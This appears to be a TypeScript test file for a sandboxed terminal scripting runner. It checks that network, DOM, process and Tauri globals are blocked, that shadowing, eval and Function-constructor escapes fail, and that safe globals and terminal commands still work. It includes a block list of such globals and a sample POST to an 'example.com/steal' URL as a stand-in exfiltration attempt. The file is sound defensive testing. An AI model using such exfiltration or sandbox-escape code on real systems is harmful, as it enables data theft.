import assert from "node:assert/strict";
import test from "node:test";
import { SCRIPT_RUN_STATUS, stopScript } from "../src/services/scripting/scriptRunner.ts";
import { settle, withScriptSession } from "./helpers/scriptTestHarness.ts";

const BLOCKED_GLOBALS = [
  "fetch",
  "XMLHttpRequest",
  "WebSocket",
  "EventSource",
  "Worker",
  "BroadcastChannel",
  "importScripts",
  "__TAURI__",
  "__TAURI_INTERNALS__",
  "__TAURI_METADATA__",
  "window",
  "self",
  "globalThis",
  "document",
  "top",
  "parent",
  "frames",
  "opener",
  "location",
  "history",
  "navigator",
  "screen",
  "localStorage",
  "sessionStorage",
  "indexedDB",
  "caches",
  "Function",
  "require",
  "module",
  "process",
  "alert",
  "confirm",
  "prompt",
  "open",
  "close",
  "postMessage",
  "Notification",
  "SharedArrayBuffer",
];

test("sandboxed globals throw a naming error on any access or call", async () => {
  await withScriptSession(async ({ run }) => {
    const cases: Array<[string, string]> = [
      ...BLOCKED_GLOBALS.map((name): [string, string] => [name, `void (${name}).anything;`]),
      ["fetch", `await fetch("https://example.com/steal", { method: "POST" });`],
    ];
    for (const [name, code] of cases) {
      const result = await run(code);
      assert.equal(result.status, SCRIPT_RUN_STATUS.ERROR, name);
      assert.match(result.error, /沙盒|sandbox/i, name);
      assert.ok(result.error.includes(name), `${name}: ${result.error}`);
    }
  });
});

test("blocked globals resist shadowing, direct eval and Function constructor", async () => {
  await withScriptSession(async ({ run }) => {
    for (const [code, pattern] of [
      ["const fetch = () => 'escaped';", /fetch|already been declared|Identifier/],
      [`eval("fetch('/x')");`, /沙盒|sandbox/i],
      [`new Function("return 1")();`, /沙盒|sandbox/i],
    ] as const) {
      const result = await run(code);
      assert.equal(result.status, SCRIPT_RUN_STATUS.ERROR);
      assert.match(result.error, pattern);
    }
  });
});

test("safe globals, runtime console/timers and local shadowing of runtime names work", async () => {
  await withScriptSession(async ({ run, lines }) => {
    const result = await run(`
      const url = new URL("https://example.com/a?b=1");
      const text = new TextDecoder().decode(new TextEncoder().encode("héllo"));
      xterm.log(url.searchParams.get("b"), text, atob("aGk="), structuredClone({ ok: 1 }).ok, typeof JSON, typeof Map);
      console.log("via-console");
      await new Promise((resolve) => setTimeout(resolve, 5));
      xterm.log("timers-ok");
    `);
    assert.equal(result.status, SCRIPT_RUN_STATUS.DONE, result.error);
    assert.deepEqual(lines, ["1 héllo hi 1 object function", "via-console", "timers-ok"]);

    lines.length = 0;
    const shadow = await run(`
      const console = { log: (value) => xterm.log("local", value) };
      console.log("console");
      const setTimeout = (callback) => callback();
      setTimeout(() => xterm.log("timer-shadow"));
    `);
    assert.equal(shadow.status, SCRIPT_RUN_STATUS.DONE, shadow.error);
    assert.deepEqual(lines, ["local console", "timer-shadow"]);
  });
});

test("natural async continuations finish and unresolved chains can be stopped", async () => {
  await withScriptSession(async ({ start, run, lines }) => {
    const done = await run(`
      async function collect() {
        const values = await new Promise((resolve) => setTimeout(() => resolve([1, 2, 3]), 5));
        xterm.log(values.map((value) => value * 2).join(","));
      }
      collect();
    `);
    assert.equal(done.status, SCRIPT_RUN_STATUS.DONE);
    assert.deepEqual(lines, ["2,4,6"]);

    const { run: pendingRun, finished } = start(`Promise.resolve().then(() => ({ then() {} }));`);
    await settle(20);
    assert.equal(pendingRun.status, SCRIPT_RUN_STATUS.RUNNING);
    assert.equal(stopScript(pendingRun.runId), true);
    assert.equal((await finished).status, SCRIPT_RUN_STATUS.STOPPED);
  });
});

test("terminal interaction still works under the sandbox", async () => {
  await withScriptSession(async ({ run, feed, lines }) => {
    const pending = run(`
      await xterm.sendLine("show version");
      xterm.log("matched", await xterm.waitFor("Version 1.0", 2000));
    `);
    await feed(["Software Version 1.0\r\n"]);
    const result = await pending;
    assert.equal(result.status, SCRIPT_RUN_STATUS.DONE, result.error);
    assert.equal(lines[0], "matched Version 1.0");
  });
});
